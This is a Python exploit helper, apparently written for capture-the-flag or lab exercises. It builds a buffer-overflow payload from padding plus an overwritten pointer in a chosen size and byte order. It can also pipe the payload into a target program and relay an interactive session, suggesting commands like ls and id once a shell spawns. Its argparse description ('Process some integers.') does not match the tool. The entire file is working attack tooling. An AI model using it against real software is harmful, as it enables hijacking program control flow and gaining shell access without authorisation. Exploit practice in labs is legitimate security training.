import argparse
from string import ascii_letters, digits
from itertools import cycle
import sys
import subprocess
import select


def parse_arguments():
    parser = argparse.ArgumentParser(description="Process some integers.")
    parser.add_argument(
        "--padding",
        type=int,
        required=True,
        help="Padding value to be used in the payload pointer.",
    )
    parser.add_argument(
        "--pointer",
        type=str,
        required=True,
        help="Pointer value to be used in the payload pointer.",
    )
    parser.add_argument(
        "--pointer-size",
        type=int,
        choices=[4, 8],
        default=8,
        help="Size of the pointer in bytes (4 or 8).",
    )
    parser.add_argument(
        "--endianness",
        type=str,
        choices=["little", "big"],
        default="little",
        help="Endianness of the pointer value.",
    )
    parser.add_argument(
        "--program",
        type=str,
        default=None,
        help="Target program to send the payload to, after the payload the user can interact with it.",
    )
    return parser.parse_args()

def main():
    args = parse_arguments()
    padding_chars = cycle(digits + ascii_letters)

    if args.pointer.lower().startswith("0x"):
        args.pointer = args.pointer[2:]

    pointer = bytes.fromhex(args.pointer)
    if args.endianness == "little":
        # Invert the byte order for little-endian
        pointer = pointer[::-1]

    padding = bytes(''.join(next(padding_chars) for _ in range(args.padding)), encoding='ascii')
    payload = padding + pointer.ljust(args.pointer_size, b"\x00") + b"\n"

    if args.program:
        # Start the target program and send the payload
        proc = subprocess.Popen(
            args.program,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        proc.stdin.write(payload)
        proc.stdin.flush()
        print("You will not see the prompt but try some commands like ls, id, pwd, etc.")

        while True:
            rlist, _, _ = select.select([sys.stdin, proc.stdout], [], [])
            for source in rlist:
                if source == sys.stdin:
                    user_input = sys.stdin.readline()
                    if user_input == "":
                        proc.terminate()
                        proc.wait()
                        exit(0)
                    proc.stdin.write(user_input.encode())
                    proc.stdin.flush()
                elif source == proc.stdout:
                    output = proc.stdout.readline()
                    sys.stdout.buffer.write(output)
                    sys.stdout.flush()
    else:
        # Print the payload directly to stdout
        sys.stdout.buffer.write(payload)
        # Print the pointer in raw binary with the specified size
        sys.stdout.flush()
        print()  # Ensure a newline at the end

if __name__ == "__main__":
    main()
